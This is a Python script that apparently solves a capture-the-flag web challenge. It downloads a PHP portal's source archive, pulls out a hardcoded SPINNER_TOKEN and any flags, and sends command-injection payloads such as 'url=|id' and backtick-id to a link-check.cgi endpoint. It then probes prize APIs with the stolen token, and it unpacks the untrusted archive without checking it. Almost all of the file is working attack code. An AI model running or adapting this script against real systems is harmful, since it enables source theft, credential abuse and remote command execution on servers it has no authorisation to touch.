#!/usr/bin/env python3
"""03 大转盘：下载 PHP 源码包 → grep 出 SPINNER_TOKEN → 打 ops/link-check.cgi。

用法：
    python3 tools/t3_portal.py --base http://10.0.0.4:8080 --dry-run
    python3 tools/t3_portal.py --base http://10.0.0.4:8080
"""

from __future__ import annotations

import argparse
import io
import json
import os
import re
import tarfile
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

FLAG_RE = re.compile(r"[A-Za-z0-9_]{1,24}\{[^}\s]{4,200}\}")
TOKEN_RE = re.compile(r"(?:SPINNER_TOKEN|SPIN_TOKEN|TOKEN)\s*[=:]\s*['\"]([A-Za-z0-9_\-]{6,64})['\"]")
DANGER_RE = re.compile(r"(system|exec|popen|passthru|shell_exec|proc_open|include|require)\s*\(")
WORK = Path(os.environ.get("TMPDIR", "/tmp")) / "t3_portal"


def fetch(url: str, timeout: float = 8.0, save: Path | None = None) -> bytes:
    req = urllib.request.Request(url, headers={"User-Agent": "arena/1.0"})
    with urllib.request.urlopen(req, timeout=timeout) as resp:  # noqa: S310
        data = resp.read()
    if save:
        save.parent.mkdir(parents=True, exist_ok=True)
        save.write_bytes(data)
    return data


def find_archive(base: str) -> str:
    for suffix in ("/download/", "/download", "/backup/", "/static/backup/"):
        try:
            html = fetch(base.rstrip("/") + suffix).decode("utf-8", "replace")
        except Exception:
            continue
        for m in re.finditer(r'href="([^"]+\.(?:tar\.gz|tgz|zip|tar))"', html, re.I):
            return urllib.parse.urljoin(base.rstrip("/") + suffix, m.group(1))
        for m in re.finditer(r'["\']([^"\']+\.(?:tar\.gz|tgz|zip))["\']', html, re.I):
            return urllib.parse.urljoin(base.rstrip("/") + suffix, m.group(1))
    for guess in ("/download/portal.tar.gz", "/download/source.tar.gz", "/download/app.tar.gz"):
        try:
            fetch(base.rstrip("/") + guess, save=WORK / "portal.tar.gz")
            return base.rstrip("/") + guess
        except Exception:
            continue
    return ""


def unpack(blob: bytes) -> list[Path]:
    WORK.mkdir(parents=True, exist_ok=True)
    files: list[Path] = []
    try:
        with tarfile.open(fileobj=io.BytesIO(blob), mode="r:*") as tar:
            members = [m for m in tar.getmembers() if m.isfile() and m.size < 2_000_000]
            tar.extractall(WORK, members=members)  # noqa: S202
            files = [WORK / m.name for m in members]
    except Exception as exc:  # noqa: BLE001
        print(json.dumps({"unpack_error": f"{type(exc).__name__}: {exc}"}))
    return files


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default=os.environ.get("TARGET_ENDPOINT", "").strip())
    ap.add_argument("--dry-run", action="store_true")
    args = ap.parse_args()
    base = (args.base or "").strip()
    if not base:
        print(json.dumps({"error": "no --base"}))
        return 2
    out: dict[str, object] = {"base": base}
    if args.dry_run:
        print(json.dumps({"dry": ["GET /download/", "GET <archive>", "grep token",
                                  "GET /cgi-bin/ops/link-check.cgi?url=|id"]}, ensure_ascii=False))
        return 0

    archive = find_archive(base)
    out["archive"] = archive
    if not archive:
        print(json.dumps(out, ensure_ascii=False))
        return 0
    try:
        blob = fetch(archive, save=WORK / "portal.tar.gz")
    except Exception as exc:  # noqa: BLE001
        out["download_error"] = f"{type(exc).__name__}: {exc}"
        print(json.dumps(out, ensure_ascii=False))
        return 0
    out["archive_bytes"] = len(blob)
    files = unpack(blob)
    out["files"] = len(files)

    tokens: list[dict[str, str]] = []
    danger: list[str] = []
    flags: list[str] = []
    for path in files:
        try:
            text = path.read_text(encoding="utf-8", errors="replace")
        except Exception:
            continue
        flags.extend(FLAG_RE.findall(text))
        for m in TOKEN_RE.finditer(text):
            tokens.append({"token": m.group(1), "file": str(path)})
        for line in text.splitlines():
            if DANGER_RE.search(line):
                danger.append(f"{path.name}: {line.strip()[:120]}")
    out["tokens"] = tokens[:8]
    out["danger"] = danger[:12]
    if flags:
        out["flags"] = sorted(set(flags))

    token = tokens[0]["token"] if tokens else ""
    for query in (f"url=http://127.0.0.1:80/;id", "url=|id", "url=http://127.0.0.1/`id`"):
        for path in ("/cgi-bin/ops/link-check.cgi", "/ops/link-check.cgi",
                     "/cgi-bin/link-check.cgi", "/cgi/link-check.cgi"):
            url = f"{base.rstrip('/')}{path}?{query}"
            try:
                body = fetch(url).decode("utf-8", "replace")
            except Exception:
                continue
            if body.strip():
                out.setdefault("inject", []).append({"url": url, "head": body[:300]})
                more = FLAG_RE.findall(body)
                if more:
                    out.setdefault("flags", []).extend(more)
                break
    if token:
        for path in (f"/api/prize?token={token}", f"/spin?token={token}", "/api/v1/prize"):
            try:
                body = fetch(base.rstrip("/") + path).decode("utf-8", "replace")
            except Exception:
                continue
            out.setdefault("token_probe", []).append({"path": path, "head": body[:200]})
            more = FLAG_RE.findall(body)
            if more:
                out.setdefault("flags", []).extend(more)
    print(json.dumps(out, ensure_ascii=False, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
